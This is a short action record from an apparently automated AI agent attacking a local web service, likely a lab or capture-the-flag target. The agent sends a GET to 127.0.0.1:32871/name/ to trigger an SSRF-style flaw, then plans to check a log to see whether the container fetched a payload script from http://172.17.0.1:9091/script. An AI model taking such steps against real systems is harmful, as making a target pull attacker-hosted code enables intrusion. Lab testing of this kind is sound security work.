# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 访问 /name/ 触发后查 server.log 验证容器是否拉取 payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; 随后检查 /tmp/ssrf_payload/server.log 判断容器是否拉取 http://172.17.0.1:9091/script","directly_call_identifier":"trigger_name_visit_check_fetch","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32871/name/"},"human_readable_thought":"访问 /name/ 触发后查 server.log 验证容器是否拉取 payload","identifier":"trigger_name_fetch"}
```

